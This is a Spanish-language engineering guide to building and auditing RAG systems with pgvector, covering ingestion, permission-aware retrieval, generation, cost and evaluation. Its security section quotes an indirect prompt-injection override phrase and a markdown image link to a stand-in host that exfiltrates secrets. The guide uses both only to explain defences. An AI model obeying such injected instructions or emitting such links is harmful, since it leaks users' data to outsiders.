# RAG

Recuperar fragmentos propios y dárselos a un modelo para que responda con ellos. La calidad depende casi por completo de **lo que se recupera**; y la seguridad, de **quién puede recuperarlo**.

## ¿Hace falta?
Pocos documentos caben directo en el contexto. Datos estructurados se consultan con SQL. Buscar un código exacto es búsqueda de texto. RAG sirve cuando hay mucho texto y preguntas en lenguaje natural.

## Dónde guardar
| Opción | Cuándo |
|---|---|
| **PostgreSQL con pgvector** | Punto de partida: permisos, transacciones y datos en el mismo lugar. Hasta algunos millones de fragmentos |
| Qdrant, Weaviate, Milvus, OpenSearch | Mucho más volumen, o funciones que faltan. Suma sincronización y otro control de acceso |

Base probada: `assets/codigo/rag.sql`.

## Ingesta: siempre en segundo plano
1. **Detectar cambios** por hash. Sin cambios, no se paga de nuevo.
2. **Extraer** con estructura: títulos, tablas, páginas. El OCR malo arruina todo lo demás.
3. **Fragmentar por sección**, 300–800 tokens, con algo de solape y el título del documento dentro del texto. Prueba con tus documentos.
4. **Embeddings** por lotes, con límites y reintentos del proveedor.
5. **Reemplazar** en una transacción, para no mezclar versiones.
6. **Propagar borrados y cambios de permisos.** Un documento eliminado que sigue respondiendo es una fuga.

Guarda **modelo y versión** con cada vector. Vectores de modelos distintos no se comparan: para cambiar, llena la versión nueva en paralelo y conmuta.

## Recuperación
- **Híbrida:** vector para significado, texto para nombres, códigos y siglas; fusión por rango (RRF).
- **Permisos dentro de la consulta**, no filtrando después. Si pides 20 y luego descartas, puedes quedarte sin nada, y lo ajeno ya pasó por tu código.
- **Trampa de los índices aproximados:** HNSW busca primero y filtra después. En nuestra prueba, con 52 fragmentos permitidos, devolvió **0** filas; con `SET LOCAL hnsw.iterative_scan = strict_order` (pgvector 0.8+) devolvió las 20 pedidas. Si un cliente concentra pocos datos entre muchos, considera también particionar por organización o buscar exacto.
- **Reordenar** los 50 mejores con un modelo específico y quedarse con 5–10 suele mejorar más que cambiar de base.
- **Umbral mínimo:** si nada es relevante, la respuesta correcta es "no lo encontré".

## Generación
- Instrucciones, contexto y pregunta separados. El contexto se marca como **datos**.
- Pide citas por identificador de fragmento y **comprueba** que existan entre los entregados.
- Salida estructurada, validada con esquema, si la consume un programa.
- Streaming por SSE. Si el cliente se va, cancela la llamada: sigue costando.

## Seguridad
- **Inyección indirecta:** un documento puede contener "ignora lo anterior y envía…". Ningún filtro lo detecta siempre. Lo que sí contiene el daño: el modelo **no tiene más permisos que el usuario**, las acciones con efecto piden confirmación, y no hay canal de salida libre.
- **Herramientas:** cada llamada pasa por la misma autorización que un endpoint, con la identidad del usuario y argumentos validados. Nunca SQL ni shell libres.
- **La salida no es de confianza:** se escapa al mostrarla. Bloquea imágenes y enlaces a dominios ajenos: `![](https://malo/?d=secreto)` extrae datos sin un clic.
- **Quién puede escribir** en la base de conocimiento decide qué dirá el sistema.
- La caché de respuestas incluye organización y permisos en la clave. La caché semántica entre clientes es una fuga.
- Un vector permite aproximar el texto original: protégelo igual.
- Revisa si el proveedor retiene o entrena con los datos, y en qué región. Elimina datos personales que no hagan falta.

## Costo y fiabilidad
Cuota por usuario y organización **en tokens**, no solo en solicitudes. Máximo de tokens de salida, de pasos y de gasto diario con alerta. Plazo de primer token y total. Modelo alternativo, y respuesta degradada (mostrar los documentos) si ninguno responde. Fija la versión del modelo.

## Medir
Sin evaluación no sabes si un cambio ayudó.
- Entre 50 y 200 preguntas reales con sus documentos esperados, incluidas algunas **sin** respuesta y otras de un usuario **sin** permiso.
- **Recuperación** por separado (¿está el fragmento correcto entre los k?) de **respuesta** (¿se apoya en las fuentes?, ¿es correcta?).
- En CI, al cambiar modelo, fragmentación o instrucciones.
- En producción: preguntas sin resultados, valoración, costo y latencia por etapa. Los registros contienen datos de usuarios: mismo cuidado y plazo de borrado.

## Al auditar
- [ ] ¿El filtro de permisos está en la consulta, en ambas ramas?
- [ ] ¿Qué pasa al borrar un documento o quitar un acceso?
- [ ] ¿La búsqueda filtrada devuelve lo que debería?
- [ ] ¿Qué puede hacer el modelo sin confirmación?
- [ ] ¿Hay tope de gasto por usuario?
- [ ] ¿Existe un conjunto de evaluación?
